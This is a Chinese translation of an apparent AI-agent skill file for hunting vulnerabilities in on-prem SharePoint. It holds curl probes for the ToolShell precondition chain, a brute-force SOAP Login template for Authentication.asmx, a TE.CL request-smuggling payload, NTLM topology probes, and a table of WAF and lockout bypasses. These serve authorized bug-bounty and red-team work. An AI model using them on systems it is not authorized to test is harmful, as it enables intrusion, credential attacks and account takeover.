---
name: hunt-sharepoint
description: Hunt Microsoft SharePoint Server (2013/2016/2019/Subscription Edition) on-prem farms — anonymous endpoint enumeration, version disclosure, legacy SOAP login bypass (Authentication.asmx), ToolShell precondition chain (CVE-2025-53770), SafeControl reflection enumeration via Picker.aspx, NTLM Type-2 AD topology disclosure, custom-branding module discovery, EoL farm permanent-CVE-window exploitation, FormDigest anonymous issuance, file-extension blocklist NOT-an-oracle pattern, custom-zone Forms auth bridging on-prem AD. Use when target has SharePoint headers (SPRequestGuid, X-MS-InvokeApp, X-SharePointHealthScore, MicrosoftSharePointTeamServices) or paths (/_layouts/15/, /_vti_bin/, /_api/, /_catalogs/).
sources: github, authorized-engagement
report_count: 5
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-sharepoint/SKILL.md](../../../../skills/hunt-sharepoint/SKILL.md)

## 高价值目标

本地部署的 SharePoint Server（on-prem）是 2025-2026 年漏洞赏金/红队工作中攻击面最丰富的企业目标之一。三股力量在此交汇：

1. **生命周期结束（EoL）且未修补的代码路径。** SharePoint Server 2013 于 2023-04-11 结束扩展支持（最终构建 `15.0.5545.1000` / KB5002381）。该日期之后发布的每个 SharePoint CVE 在 SP2013 场上都是**永久未修补**的。SP2016 将于 2026-07-14 到达 EoL；SP2019 将于 2026-07-14 到达 EoL（截至 2026 年 5 月只剩 2 个月）；目前只有 SP Subscription Edition 仍处于积极支持期。
2. **CVE-2025-53770 / 53771 "ToolShell"**：2025 年 7 月针对 SPE / SP2019 / SP2016 的紧急带外修补链。易受攻击的代码路径（匿名访问 `/_layouts/15/ToolPane.aspx?DisplayMode=Edit` + 匿名 `__REQUESTDIGEST` + 未加密的 ViewState）同样存在于 **SP2013 中**，并且永远不会获得修复。
3. **自定义品牌登录页遗忘了旧版 SOAP 登录。** 带有 `Login` SOAP 操作的 `/_vti_bin/Authentication.asmx` 相当于 SharePoint 版的 WordPress XMLRPC 绕过：即使品牌化 UI 设有锁定机制，在大多数场上它也允许匿名提交原生 Forms 凭据且没有速率限制。

**最高价值的 SharePoint 目标：**

- **仍暴露在公网的 SP2013 场**：自 2023 年 4 月以来每个 CVE 都未修补。属于严重（Critical）级别发现项。
- **由企业集成商构建在 SharePoint 上的经销商/合作伙伴/供应商门户**（德国 VW 集团、某企业系统集成商等）：高影响业务数据，通常嵌套在公司 AD 树中。
- **带匿名 Forms 认证区域的 SharePoint 场**：Authentication.asmx 变得可被匿名暴力破解。
- **位于公司 AD 父林内的 SharePoint**：NTLM Type-2 泄露（见 `hunt-ntlm-info`）会暴露父林成员关系。
- **集成 Telerik 的 SharePoint 安装**：在 SharePoint 自身的反序列化接收点之上还有额外的反序列化接收点。

**回报最高的资产类型：** 互联网可达的 SP Server（任意版本）> 带自定义解决方案挂钩的 SP Online > 仅在攻陷 VPN 后才可触达的内网 SP。

---

## 攻击面信号

**响应头指纹（任意一项即足够；通常多项同时出现）：**

```
SPRequestGuid: <GUID>                           (always — anonymous and authenticated)
X-MS-InvokeApp: 1; RequireReadOnly              (SharePoint web request)
X-SharePointHealthScore: 0                      (SharePoint specific)
SPIisLatency: <ms>                              (SharePoint internal timing)
SPRequestDuration: <ms>                         (SharePoint request duration)
MicrosoftSharePointTeamServices: 15.0.0.0      (often stripped by ELB — but if present, exact version)
X-Forms_Based_Auth_Required: <login URL>        (Forms-auth zone indicator)
X-Forms_Based_Auth_Return_Url: <return URL>     (Forms-auth zone indicator)
X-MSDAVEXT_Error: 917656; Access denied...      (WebDAV extension active)
DAV: 1, 2                                       (WebDAV verbs supported)
Set-Cookie: ASP.NET_SessionId=...               (always — IIS session)
Set-Cookie: FedAuth=...; rtFa=...               (claims-mode auth)
Set-Cookie: WSS_FullScreenMode=...              (SharePoint UI mode)
```

**URL / 路径指纹：**

```
/_layouts/15/                  (SP2013+ layouts root — SP2010 used /_layouts/ without the 15)
/_layouts/14/                  (legacy SP2010 — almost EoL since 2020-10-13)
/_layouts/16/                  (some SP2019 / SPE)
/_vti_bin/                     (FrontPage-RPC + SOAP services)
/_vti_pvt/                     (FrontPage-RPC config — usually 403)
/_vti_inf.html                 (almost always anonymous; contains FPVersion banner)
/_api/                         (modern REST API)
/_api/$metadata                (OData metadata — often anonymous + large)
/_api/contextinfo              (FormDigest issuer — POST only)
/_catalogs/                    (site catalogs: masterpage, wp, lt, theme, solutions)
/_catalogs/users/simple.aspx   (user list — usually 403)
/_layouts/15/start.aspx        (anonymous landing — leaks version)
/_layouts/15/ToolPane.aspx     (web part editor — ToolShell sink)
/_layouts/15/Picker.aspx       (people/list picker — SafeControl recon)
/_layouts/15/download.aspx     (SP-internal file resolver — NOT outbound SSRF)
/_layouts/15/Authenticate.aspx (forms-auth redirector)
/_layouts/15/SignOut.aspx      (logout)
/_layouts/15/error.aspx        (error page — anonymous)
/_layouts/15/AccessDenied.aspx (denied page — anonymous)
/_layouts/15/scriptresx.ashx?culture=en-us&name=core    (resource bundle leak)
/_layouts/15/<Customer>/       (custom-branding modules — see Methodology step 8)
/_vti_bin/Authentication.asmx  (THE legacy login bypass — see hunt-auth-bypass Legacy-Protocol Matrix)
/_vti_bin/SharedAccess.asmx    (often anon-readable)
/_vti_bin/lists.asmx           (auth-required on hardened farms)
/_vti_bin/sites.asmx           (auth-required on hardened farms)
/_vti_bin/sts/                 (Security Token Service — usually 302 to error)
/sites/<name>/                 (site collections)
/personal/<user>/              (MySite / OneDrive-for-Business)
```

**响应体信号（HTML 响应中）：**

```
<meta name="GENERATOR" content="Microsoft SharePoint" />
RegisterSod("...","/_layouts/15/...");                    (Script-on-demand registration)
var g_initUrl='';                                          (start.aspx MDS state)
__REQUESTDIGEST                                            (CSRF token — leaks even to anon if endpoint mis-configured)
__VIEWSTATEENCRYPTED=""                                    (Sign-only ViewState — see hunt-aspnet)
"LibraryVersion":"15.0.X.XXXX"                             (in _api/contextinfo response)
Version:15, webPermMasks:{High:0,Low:                      (in start.aspx body)
HelpWindowKey('WSSEndUser_troubleshooting                  (anonymous error.aspx body)
```

**技术栈信号：**

- `Server: Microsoft-IIS/10.0` + 以 `/_layouts/15/` 开头的路径 → SharePoint 2013/2016/2019/SE
- SharePoint 前置 AWS ELB / ALB → 可能出现跨节点 ViewState MAC 问题（见 hunt-aspnet）
- `/_api/web/CurrentUser` 上的 `WWW-Authenticate: NTLM` → 双重认证（Forms + NTLM）；使用 `hunt-ntlm-info` 进行 AD 拓扑披露
- `*.test.<customer>.tld` → 生产 SharePoint 的测试/预发镜像；数据通常从生产环境镜像而来

---

## 分步漏洞挖掘方法论

1. **识别 SharePoint 版本指纹。** 构建号会通过多条路径匿名泄露。立即将结果映射到 CVE 矩阵。

   ```bash
   # Method 1: _vti_inf.html (always anonymous, always present)
   curl -sk "https://target.example/_vti_inf.html"
   # → FPVersion="15.00.0.000" (15.x = SP2013, 16.x = SP2016/2019/SE)

   # Method 2: _api/contextinfo POST (anonymous on most farms)
   curl -sk -X POST "https://target.example/_api/contextinfo" \
     -H "Accept: application/json;odata=verbose" \
     | jq -r '.d.GetContextWebInformation.LibraryVersion'
   # → "15.0.5545.1000" (full build number)

   # Method 3: /_layouts/15/start.aspx body
   curl -sk "https://target.example/_layouts/15/start.aspx" \
     | grep -oE "15\.[0-9]+\.[0-9]+\.[0-9]+|16\.[0-9]+\.[0-9]+\.[0-9]+"
   ```

   **映射到 CVE 矩阵：**

   | 构建             | 版本           | 状态               | 生命周期结束后未修补的显著 CVE                                                                                           |
   | ---------------- | -------------- | ------------------ | ------------------------------------------------------------------------------------------------------------------------ |
   | `15.0.5545.1000` | SP2013 最终 CU | **EoL 2023-04-11** | CVE-2023-29357, CVE-2023-33160/33157/36941, CVE-2024-21318/30043/38023/38024/38094, CVE-2025-53770/53771, CVE-2025-29794 |
   | `16.0.10416.x`   | SP2016         | EoL 2026-07-14     | 取决于补丁级别                                                                                                           |
   | `16.0.10417.x+`  | SP2019 / SE    | 活跃支持           | 查看 Microsoft 每月补丁星期二                                                                                            |

2. **匿名端点矩阵探测。** 一次遍历下表中的每个端点。任何匿名可访问的内容都会成为攻击链的一部分。

   ```
   /_vti_inf.html                                          → version disclosure
   /_layouts/15/start.aspx                                 → version disclosure + session minting
   /_layouts/15/blank.htm                                  → benign anchor for smuggling probes
   /_layouts/15/error.aspx                                 → request-validator behaviour probe
   /_layouts/15/Authenticate.aspx?Source=                  → redirect-chain behaviour
   /_layouts/15/AccessDenied.aspx?Source=                  → redirect-chain behaviour
   /_layouts/15/SignOut.aspx                               → logout — anonymous OK
   /_layouts/15/closeConnection.aspx                       → anonymous OK
   /_layouts/15/scriptresx.ashx?culture=en-us&name=SP.Res  → 35KB localised strings
   /_layouts/15/scriptresx.ashx?culture=en-us&name=core    → 277KB localised strings
   /_layouts/15/ToolPane.aspx?DisplayMode=Edit             → ToolShell precondition (THIS IS THE BIG ONE)
   /_layouts/15/Picker.aspx                                → SafeControl recon (see step 6)
   /_layouts/15/<CustomerName>/pages/login/customlogin.aspx    → custom Forms login (replace `<CustomerName>` with target's customer name)
   /_vti_bin/Authentication.asmx                           → legacy SOAP login — anonymous brute-force (CRITICAL)
   /_vti_bin/Authentication.asmx?WSDL                      → WSDL — confirms Login + Mode ops
   /_vti_bin/SharedAccess.asmx                             → often anonymous
   /_vti_bin/spsdisco.aspx                                 → SP service discovery
   /_api/contextinfo (POST)                                → anonymous FormDigest mint (HIGH)
   /_api/$metadata                                         → 381KB API surface enumeration
   /_api/Search                                            → search service descriptor
   /_api/web/CurrentUser                                   → 401 anon BUT WWW-Authenticate: NTLM leaks AD info (see hunt-ntlm-info)
   ```

3. **通过 Authentication.asmx 的旧版 SOAP 登录绕过。** 交叉引用 `hunt-auth-bypass` 的 Legacy-Protocol Matrix。标准探测：

   ```bash
   # First: confirm Mode = Forms (else this attack vector is N/A)
   curl -sk -X POST "https://target.example/_vti_bin/Authentication.asmx" \
     -H "Content-Type: text/xml; charset=utf-8" \
     -H "SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Mode" \
     -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Mode xmlns="http://schemas.microsoft.com/sharepoint/soap/" /></soap:Body></soap:Envelope>'
   # → <ModeResult>Forms</ModeResult>  ← target is exploitable
   # → <ModeResult>Windows</ModeResult>  ← target uses Windows auth only; this vector N/A

   # Then: confirm no rate limit / no lockout (synthetic non-existent users ONLY)
   # Send 10 bursts at "burst-test-synthetic-zzz" with distinct wrong passwords
   # If all 10 return 200 / 431 bytes / uniform timing → confirmed unlimited brute-force surface
   ```

   **严重性：** 当匿名可达 + 无速率限制 + 无锁定时为 Critical。即使尚未演示认证成功也应按漏洞赏金提交：漏洞在于*不受限制的凭据校验*，而不是“我破解了 X 个凭据”。

4. **ToolShell 前置条件链探测**（CVE-2025-53770 类）。三个子请求：

   ```bash
   # Sub-step a: anonymous GET on ToolPane.aspx
   curl -sk "https://target.example/_layouts/15/ToolPane.aspx?DisplayMode=Edit"
   # Body should contain: __REQUESTDIGEST="0x...,..."  AND  __VIEWSTATEENCRYPTED=""
   # If both: precondition stack is anonymous-reachable.

   # Sub-step b: anonymous POST to /_api/contextinfo
   curl -sk -X POST "https://target.example/_api/contextinfo" \
     -H "Accept: application/json;odata=verbose" \
     | jq -r '.d.GetContextWebInformation.FormDigestValue'
   # Should return a valid digest with 1800s validity.

   # Sub-step c: anonymous POST to ToolPane.aspx with that digest as X-RequestDigest
   curl -sk -X POST "https://target.example/_layouts/15/ToolPane.aspx?DisplayMode=Edit" \
     -H "X-RequestDigest: <digest from step b>" \
     --data "MSOSPWebPartManager_DisplayModeName=Browse&MSOTlPn_Button=none"
   # Should return 200 OK — server treats anonymous-with-digest as authorised state-changing POST.
   ```

   **严重性：** 对 EoL SP2013 为 Critical（永远不会发布补丁）。对 SP2016/2019/SE，如果 `__VIEWSTATEENCRYPTED` 非空则为 High（加密的 ViewState 缓解反序列化攻击臂，但前置条件仍提示配置错误）。

   **重要：** 不要实际投递恶意 ViewState payload。前置条件链本身就是报告所需的充分证据。在真实的 CVE-2025-53770 链中，machineKey 恢复不是 RCE 的前置条件：认证绕过（CVE-2025-49706，构造指向 ToolPane.aspx 的 Referer）+ 不安全反序列化（CVE-2025-49704）会在不知道 machineKey 的情况下产出初始 web shell。随后 `<machineKey>`（ValidationKey/DecryptionKey）由该 web shell 转储，用于伪造签名的 `__VIEWSTATE` 以进行持久化/未认证的再次利用。因此 machineKey 是首次 RCE 与持久化攻击臂的战利品，而不是它前面的闸门：不要仅因 machineKey 未知就低估一个可利用的场。

5. **NTLM Type-2 AD 拓扑泄露。** 完整方法论交叉引用 `hunt-ntlm-info`。快速检查：

   ```bash
   # Use Burp send_http1_request with keep-alive, or Python raw socket
   # Anonymous Type-1 with NetBIOS-info request flag:
   #   Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==
   # Decode the Type-2 challenge → leaks NetBIOS domain, DNS forest, computer name
   ```

   **严重性：** 与互联网暴露 + 默认 `WIN-XXXXXXXXXXX` 主机名组合时为 Medium；否则为 Informational。

6. **通过 Picker.aspx 枚举 SafeControl。** Picker.aspx 根据类是否存在区分两种错误状态：
   - 类型存在但未列入白名单：`"Only PickerDialog types can be used with the dialog. The type should be configured as a safecontrol in this site."`
   - 类型不存在：`"Could not load type '<Class>' from assembly 'Microsoft.SharePoint, Version=15.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c'."`

   向其中输入 `Microsoft.SharePoint.*.WebControls.*` 和 `Microsoft.SharePoint.WebPartPages.*` 类型词表以枚举可达类。该列表本身就是针对 CVE-2019-0604 系列链的侦察。

   ```bash
   for cls in \
     "Microsoft.SharePoint.WebControls.PeopleEditor" \
     "Microsoft.SharePoint.WebControls.ItemPicker" \
     "Microsoft.SharePoint.WebPartPages.DataFormWebPart" \
     ; do
     curl -sk "https://target.example/_layouts/15/Picker.aspx?PickerDialogType=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))' "$cls")&typeName=System.String" \
       | grep -oE "<title>[^<]+</title>"
   done
   ```

7. **`download.aspx` 不是出站 SSRF：识别它，别浪费时间。** SP 的 `/_layouts/15/download.aspx?SourceUrl=` 是 **SP 内部路径解析器**，而非通用 URL 抓取器。其行为如下：
   - 外部 URL（`http://evil.example.com/x`）→ 500，并返回 `"The Web application at <URL> could not be found"`：服务器尝试将其作为 SP Web 应用解析，并未抓取。
   - 同源文件 URL → 500，并返回 `"<nativehr>0x81070211</nativehr>...Cannot open file '<path>'"`：服务器尝试 SPFile.OpenBinary，但文件不存在。
   - 匹配扩展名阻止列表的文件（`.ashx`、`.asmx`、`.svc`、`.config`）→ 500，并返回 `"file blocked from this Web site by the server administrators"`，无论文件是否存在。
   - `file://`、UNC 路径、`gopher://` 等 → 500，并返回 `"Value does not fall within the expected range"`：URL scheme 验证器拒绝。

   **错误消息回显 URL 不是 SSRF 的确认。** 在声称之前通过 Burp Collaborator OOB 确认。（交叉引用 `hunt-ssrf` 的 OOB-Or-It-Didn't-Happen Gate。）在授权评估项目中已验证为阴性：跨 12+ 个接受 URL 的 SP 参数发送 38 个带 Collaborator 标记的 payload → 零回调。

   扩展名阻止列表看起来也像“文件存在性预言机”（存在与不存在返回不同响应），但它实际上只是 SP 的文件扩展名策略。不要从阻止列表响应推断文件是否存在。

8. **自定义品牌模块枚举。** 客户定制的 SP 安装几乎总有 `/_layouts/15/<CustomerName>/` 目录树。从登录 URL 找出名称（例如 `/_layouts/15/<CustomerName>/pages/login/customlogin.aspx` → 客户名为 `<CustomerName>`）。然后探测：

   ```bash
   for sub in pages Pages js Js JS css scripts handlers controls images config data services api; do
     curl -sk -o /dev/null -w "%{http_code} %{size_download}\n" \
       "https://target.example/_layouts/15/CustomerName/$sub/"
     # 301/302 with auth-redirect = directory exists; 404 = missing; 403 = directory listing blocked but path valid
   done
   ```

   JS 包通常包含硬编码的端点 URL、隐藏路由、内部 API 路径。使用适当的 `Referer` 头拉取每个包（部分包有 referer 门控）。

9. **搜索服务探测。** `/_api/Search` 匿名返回一个小型 JSON 描述符。如果 Search Service Application 未运行，`/_api/search/query?querytext='X'` 会返回带堆栈跟踪的 500：有用的基础设施泄露，但不能直接利用。

10. **认证后的登录后面**（如果你有有效凭据）：
    - `/_api/web/Lists`：枚举列表
    - `/_api/web/SiteUsers`：枚举用户
    - `/_api/web/getfolderbyserverrelativeurl('/Shared Documents')/Files`：文件枚举
    - `/_layouts/15/people.aspx`：用户列表
    - 客户自定义品牌模块：检查 IDOR、业务逻辑
    - 工作流服务（`/_api/SP.WorkflowServices.*`）

---

## payload 与检测模式

**Authentication.asmx Login（典型的暴力破解端点）：**

```xml
POST /_vti_bin/Authentication.asmx HTTP/1.1
Host: target.example
Content-Type: text/xml; charset=utf-8
SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Login
Content-Length: 376

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <Login xmlns="http://schemas.microsoft.com/sharepoint/soap/">
      <username>USERNAME</username>
      <password>PASSWORD</password>
    </Login>
  </soap:Body>
</soap:Envelope>
```

响应码：

- `<ErrorCode>NoError</ErrorCode>` → 认证成功；随后出现 `<CookieName>FedAuth</CookieName>` 和 `<TimeoutSeconds>...</TimeoutSeconds>`
- `<ErrorCode>PasswordNotMatch</ErrorCode>` → 认证失败（对不存在的用户也一致，因此错误字符串不泄露枚举信息）
- 500 + `<faultstring>Value cannot be null. Parameter name: userName</faultstring>` → 空用户名

**ToolShell 前置条件复现：**

```bash
# Step 1: anon GET ToolPane.aspx
TP=$(curl -sk "https://target.example/_layouts/15/ToolPane.aspx?DisplayMode=Edit")
echo "$TP" | grep -oE '__VIEWSTATEENCRYPTED" id="__VIEWSTATEENCRYPTED" value="[^"]*"'
# If value="" → precondition

# Step 2: anon FormDigest
DIGEST=$(curl -sk -X POST "https://target.example/_api/contextinfo" \
  -H "Accept: application/json;odata=verbose" \
  | jq -r '.d.GetContextWebInformation.FormDigestValue')
echo "Digest: ${DIGEST:0:40}..."

# Step 3: anon POST ToolPane with digest
curl -sk -X POST -H "X-RequestDigest: $DIGEST" \
  --data "MSOSPWebPartManager_DisplayModeName=Browse&MSOTlPn_Button=none" \
  "https://target.example/_layouts/15/ToolPane.aspx?DisplayMode=Edit" \
  -w "\ncode=%{http_code} size=%{size_download}\n"
```

**AWS ELB + SP IIS 后端上的 HTTP TE.CL 请求走私**（在 AWS ELB 后的 SP 场上表现一致）：

```
POST /_layouts/15/blank.htm HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /404 HTTP/1.1
Host: x
Content-Length: 15

x=1
0

```

预期的后端挂起：约 12 s，对比约 0.16 s 基线（在 5 次试验中一致）。混淆变体（`Transfer-Encoding : chunked`、`transfer-encoding: chunked`、尾随空格、大小写混合）会产生类似的约 6 s 挂起。

**Picker.aspx SafeControl 侦察：**

```bash
curl -sk "https://target.example/_layouts/15/Picker.aspx?PickerDialogType=Microsoft.SharePoint.WebPartPages.DataFormWebPart&typeName=System.String" \
  | grep -oE "<title>[^<]+</title>"
# "Only PickerDialog types..." = exists, not whitelisted
# "Could not load type..."    = does not exist
```

---

## 常见根本原因

1. **`/_vti_bin/Authentication.asmx` 在公共区域 IIS 绑定上保持启用。** SharePoint 管理员在自定义登录 UI 上启用 Forms 认证，却没有意识到旧版 SOAP Login 端点可独立访问。

2. **布局页上的 `viewStateEncryption="Auto"`。** SharePoint 默认的 ViewState 模式对没有敏感表单字段的页面仅签名。ToolPane.aspx 之类的页面带有 `__VIEWSTATEENCRYPTED=""`：如果 machineKey 泄露即可利用。

3. **`/_api/contextinfo` POST 可匿名访问。** SharePoint Online 和 SPE 2024-07+ 要求 contextinfo 认证。较早版本和大多数 SP2013 场允许匿名 POST → 返回有效期 1800s 的 FormDigest 令牌。这是第二个 ToolShell 前置条件。

4. **公共区域 IIS 绑定上启用 NTLM。** 默认双重认证（Forms + NTLM）使 NTLM Negotiate 可被匿名互联网用户使用。Type-2 挑战会泄露 AD 拓扑。

5. **已过 EoL 的 SP2013 场仍暴露在互联网。** Microsoft 扩展支持已于 2023-04-11 结束。2023 年 4 月之后每个 SharePoint CVE 都未修补。在企业集成商场景中很常见（公司父 AD 内的系统集成商、SI 管理的经销商门户）。

6. **把 web.config 中的 `<SafeControl>` 白名单当作唯一闸门。** Picker.aspx 强制执行 `instanceof PickerDialog` 检查，这已修补原始 CVE-2019-0604 攻击向量；但底层 SafeControl 模型本身可通过 Picker.aspx 错误差异被匿名枚举。

7. **AWS ELB + SP IIS 未显式规范化 Transfer-Encoding。** 默认 ELB 将 `Transfer-Encoding` 转发到后端 IIS；当两者同时存在时，IIS 对 `Content-Length` 的解释与 ELB 不同步。多种 TE 混淆变体可绕过简单 WAF 规则。

8. **默认 Windows 安装程序主机名（`WIN-XXXXXXXXXXX`）从未重命名。** 仓促部署的信号；与 SQL 后端默认服务账户密码、Central Admin 默认场账户密码等相关。

9. **自定义品牌模块（`/_layouts/15/<Customer>/`）JS 包通过 `?v=YYYYMMDD` 查询字符串加载。** 查询字符串暴露最后修改日期：有助于判断“此应用仍在积极维护”还是“此应用已废弃”。

10. **当 AWS ELB 未将会话亲和性固定到单个 WFE 时出现跨节点 ViewState MAC 失败。** 运营上已损坏（用户每次 POST 都遇到 500）；安全上会在错误消息中广播场拓扑。

---

## 绕过技术

| 防御                                                                              | 绕过 / 侦察策略                                                                                                                        |
| --------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| 带锁定 / CAPTCHA / MFA 的品牌化 `customlogin.aspx`                                | `/_vti_bin/Authentication.asmx` 旧版 SOAP：这些防护均不适用                                                                            |
| `WWW-Authenticate: NTLM` 要求已认证调用者                                         | 默认 IIS `extendedProtection=None` 允许匿名引出 Type-2 挑战，见 `hunt-ntlm-info`                                                       |
| `MicrosoftSharePointTeamServices` 头在 ELB 被剥离                                 | `/_layouts/15/start.aspx` 的响应体仍会泄露版本；另外还有 `/_api/contextinfo` 的 `LibraryVersion`                                       |
| `/_vti_bin/lists.asmx` 返回 403（SharedAccess.asmx / Authentication.asmx 仍开放） | 不同服务有不同 ACL；分别枚举所有 asmx                                                                                                  |
| `/_api/web/CurrentUser` 返回带堆栈跟踪 JSON 的 401                                | 即使认证拒绝响应也会泄露堆栈跟踪；结合版本泄露使用                                                                                     |
| 匿名签发 `__REQUESTDIGEST`（ToolShell 前置条件）                                  | 配合匿名 ToolPane POST + 未加密 ViewState；反序列化接收点无需 machineKey 即可实现 RCE，随后由 shell 转储 machineKey 以进行持久化再利用 |
| 设置了自定义错误页                                                                | 触发不同代码路径（XML 形式的 ViewState → 双解析器错误差异，见 `hunt-aspnet`）                                                          |
| WAF 在查询中阻止 `<`                                                              | 将 payload 移至 Cookie / Referer / SOAP body：请求验证器不会触达这些上下文                                                             |
| 通过 SafeControl 补丁阻止 `Microsoft.SharePoint.WebPartPages.DataFormWebPart`     | 枚举 SafeControl 列表；寻找可绕过继承闸门的子类                                                                                        |
| HTTP/2 H2.CL 走私                                                                 | AWS ALB 通常不宣告 `h2` ALPN：通过 `openssl s_client -alpn h2,http/1.1` 尽早排除该家族                                                 |
| Authenticate.aspx 将 `Source=` 包装进 ReturnUrl                                   | 使用有效凭据测试认证后行为；认证前链会安全地包装一切                                                                                   |

---

## Gate 0 验证

在撰写报告之前：

1. **攻击者现在能做什么？**
   - Authentication.asmx 匿名 + 无速率限制 → **Critical**（不受限制的凭据校验；密码喷洒 + 来自 NTLM 的 UPN 格式 = 端到端 ATO 路径）
   - 完整 ToolShell 前置条件链（匿名 GET + 匿名 FormDigest + 匿名 POST + 未加密 VS）+ EoL SP2013 → **Critical**（通过有充分文档的公开利用链实现 RCE，且永远不会发布补丁）
   - NTLM Type-2 AD 拓扑泄露 + 默认 Windows 主机名 → **Medium**
   - 仅 SP2013 EoL → **Medium-Low**（合规/卫生问题；漏洞赏金项目各有不同，部分接受，很多拒绝）
   - 无已确认 Collaborator 回调的 `download.aspx` URL 回显 → **不是 SSRF：撤回**

2. **你是否已复现完整链到攻击者可达成的影响？**
   - 对于 Authentication.asmx：具有统一时序的 10 连发测试（证明无速率限制）即可。不要实际破解凭据。
   - 对于 ToolShell：前置条件链（步骤 a+b+c）即可。不要投递恶意 payload。
   - 对于 NTLM：展示 AD 拓扑字段的 AV-pair 解码即可。

3. **能否从干净 shell 在 <10 分钟内复现？**
   - Authentication.asmx：2 条 curl 命令。
   - ToolShell 前置条件：3 条 curl 命令。
   - NTLM Type-2：1 段 Python 代码（AV-pair 解码器）。

---

## 真实影响示例

### 场景 A：一次针对 EoL 本地部署场的授权 SharePoint 评估项目

目标：`https://target-portal.example/`：SharePoint Server 2013 构建 `15.0.5545.1000`（KB5002381 / 2023 年 4 月最终 EoL CU）。租户 = 公司全局 AD（`customer.parent-corp.example`）内的系统集成商租户（Swiss <ParentCorp> 进口商）。服务器主机名 `WIN-XXXXXXXXXXX`（默认 Windows 安装程序模式）。

提交了 11 个发现项：3 个 Critical、2 个 Medium、6 个 Low/Info。三个 Critical 是：

1. **Authentication.asmx 匿名凭据暴力破解**：10 连发测试显示统一的 0.6-0.9 s 时序，无速率限制、无锁定、无 CAPTCHA、无 MFA 挑战。响应均为相同的 431 字节。
2. **HTTP 请求走私 TE.CL**：5/5 次试验显示后端挂起 12.18 s，基线为 0.16 s。另 4 种混淆变体（冒号前空格、尾随空格、小写、大小写混合）显示 6.16 s 挂起，每一种都绕过了简单 WAF 规则。
3. **ToolShell 前置条件链**：匿名 GET ToolPane.aspx（200）+ 匿名 POST `/_api/contextinfo`（200，有效 FormDigest）+ 带 digest 的匿名 POST ToolPane.aspx（200，无认证挑战）+ `__VIEWSTATEENCRYPTED=""`。EoL SP2013 上的永久零日漏洞。

另有 Medium 级：NTLM Type-2 泄露完整 AD 拓扑（`customer.parent-corp.example`、`WIN-XXXXXXXXXXX`）；SP2013 EoL 暴露。

### 场景 B：正确识别 `/_layouts/15/download.aspx?SourceUrl=` 不是 SSRF（节省时间的示例）

同一目标。初始扫描将 `download.aspx?SourceUrl=http://oob.example.com/` 标记为 SSRF，因为服务器在 500 错误标题中回显了该 URL（`"The Web application at http://oob.example.com/ could not be found"`）。跨 12+ 个接受 URL 的 SP 参数发送的 38 个带 Collaborator 标记的 payload → 零 DNS/HTTP 回调。结论：`download.aspx` 是 SP 内部的 `SPWebApplication` / `SPFile` 解析器，不是通用 URL 抓取器。“回显”只是服务端错误字符串格式化。遵循 `hunt-ssrf` 的 OOB-Or-It-Didn't-Happen Gate，避免了提交一个 N/A 发现项。

### 场景 C：通过 Picker.aspx 验证 CVE-2019-0604 补丁

同一目标。向 Picker.aspx 输入 `Microsoft.SharePoint.WebPartPages.DataFormWebPart`（经典的 CVE-2019-0604 反序列化 gadget）返回 `"Only PickerDialog types can be used with the dialog. The type should be configured as a safecontrol in this site."`，这意味着该类型存在且可通过反射触达，但对话框框架的 `instanceof PickerDialog` 补丁正确地拒绝了它。针对原始 CVE-2019-0604 攻击向量的补丁已就位。类存在性枚举本身则成为未来任何不经过继承闸门的 CVE-2019-0604 系列链的侦察。

---

## 交叉引用

- **Authentication.asmx 旧版 SOAP 登录** → 参见 `hunt-auth-bypass` Legacy-Protocol Matrix 中 WordPress-XMLRPC 的等效模式。
- **NTLM Type-2 AD 拓扑泄露** → 参见 `hunt-ntlm-info` 获取 AV-pair 解码器 + 严重性评分标准。
- **ViewState 双解析器反模式、machineKey 恢复、请求验证器绕过** → 参见 `hunt-aspnet`。
- **AWS ELB + IIS 上的 HTTP 请求走私** → 参见 `hunt-http-smuggling`。
- **对任何 SP 上 SSRF 断言的 OOB 确认** → 参见 `hunt-ssrf` OOB-Or-It-Didn't-Happen Gate。
- **在将卫生类发现项当作漏洞赏金提交之前确认评估项目类型** → 参见 `bb-methodology` PART 0 Mode-Confirmation Gate。

---

## 相关技能与链

- **`hunt-auth-bypass`**：旧版 SOAP `/_vti_bin/Authentication.asmx` 在配置错误的场上接受匿名 Login 调用。链原语：SharePoint 匿名 SOAP 登录探测 → 若响应产生 cookie 或成功差异 → `hunt-auth-bypass` 暴力破解矩阵（通过时序枚举用户名、对同一绕过 ADFS 级锁定的 SOAP 端点进行低速慢速密码喷洒）→ 有效凭据 → `/_layouts/15/` 认证后面。
- **`hunt-ntlm-info`**：每个 SharePoint 场都会在 `/_vti_bin/` 上匿名宣告 `WWW-Authenticate: NTLM`。链原语：捕获 SharePoint NTLM Type-2 挑战 → `hunt-ntlm-info` AV_PAIR 解码产出 NetBIOS 域名 + 内部 DNS 林 + DC 主机名 → 将该域名输入 `m365-entra-attack` ROPC 用户枚举喷洒，针对与该域名绑定的租户。
- **`hunt-aspnet`**：SharePoint 底层是 ASP.NET Webforms；ViewState、machineKey 和 SafeControl 反射均适用。链原语：SharePoint 版本泄露 → 确认缺少补丁级别 → `hunt-aspnet` ViewState 双解析器 MAC 绕过 → 反序列化 gadget → 以场账户身份在 `w3wp.exe` 中实现 RCE。
- **`hunt-rce`**：ToolShell 前置条件链（CVE-2025-53770）是当前高影响的 SP RCE 路径。链原语：满足 ToolShell 前置条件（通过 CVE-2025-49706 认证绕过使 `/_layouts/15/ToolPane.aspx?DisplayMode=Edit` 可达，即构造指向 ToolPane.aspx 的 `Referer` 头，且版本易受攻击）→ `hunt-rce` 反序列化 gadget 链 → SYSTEM/场账户 shell → 通过窃取的本地服务账户令牌，借 `m365-entra-attack` 横向移动到 Entra 同步身份。
